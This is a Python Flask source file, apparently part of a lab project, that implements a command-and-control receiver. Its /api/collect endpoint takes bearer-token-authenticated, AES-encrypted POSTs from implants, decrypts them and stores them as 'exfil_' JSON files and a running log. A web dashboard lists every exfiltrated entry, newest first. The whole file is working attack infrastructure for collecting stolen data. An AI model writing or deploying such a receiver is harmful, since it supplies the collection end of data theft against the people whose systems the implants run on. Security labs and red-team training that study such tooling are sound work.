# server.py - Flask C2 receiver with web UI
from flask import Flask, request, jsonify, render_template
import json
import os
from datetime import datetime
from crypto_utils import decrypt_json
from config import AES_KEY, AUTH_TOKEN  # we'll create config.py in receiver

app = Flask(__name__)

# Ensure data directory exists
DATA_DIR = "data"
os.makedirs(DATA_DIR, exist_ok=True)

@app.route('/api/collect', methods=['POST'])
def collect():
    # Verify auth token
    auth_header = request.headers.get('Authorization', '')
    if not auth_header.startswith('Bearer '):
        return jsonify({"error": "Missing or invalid authorization"}), 401
    token = auth_header.split(' ')[1]
    if token != AUTH_TOKEN:
        return jsonify({"error": "Invalid token"}), 401
    
    # Get encrypted data
    data = request.get_json()
    if not data or 'encrypted_data' not in data:
        return jsonify({"error": "Missing encrypted_data"}), 400
    
    try:
        decrypted = decrypt_json(data['encrypted_data'], AES_KEY)
    except Exception as e:
        app.logger.error(f"Decryption failed: {e}")
        return jsonify({"error": "Decryption failed"}), 400
    
    # Store received data
    timestamp = datetime.utcnow().strftime("%Y%m%d_%H%M%S_%f")
    filename = os.path.join(DATA_DIR, f"exfil_{timestamp}.json")
    with open(filename, 'w') as f:
        json.dump(decrypted, f, indent=2)
    
    # Also append to a cumulative log for easy viewing
    log_file = os.path.join(DATA_DIR, "all_received.jsonl")
    with open(log_file, 'a') as f:
        f.write(json.dumps({"timestamp": timestamp, "data": decrypted}) + "\n")
    
    return jsonify({"status": "received", "id": timestamp}), 200

@app.route('/')
def dashboard():
    # Read all exfiltrated files and display
    entries = []
    if os.path.exists(os.path.join(DATA_DIR, "all_received.jsonl")):
        with open(os.path.join(DATA_DIR, "all_received.jsonl"), 'r') as f:
            for line in f:
                try:
                    entry = json.loads(line)
                    entries.append(entry)
                except:
                    pass
    # Reverse so newest first
    entries.reverse()
    return render_template('dashboard.html', entries=entries)

if __name__ == '__main__':
    # For production use a proper WSGI server (gunicorn), but for lab this is fine
    app.run(host='0.0.0.0', port=5000, debug=False)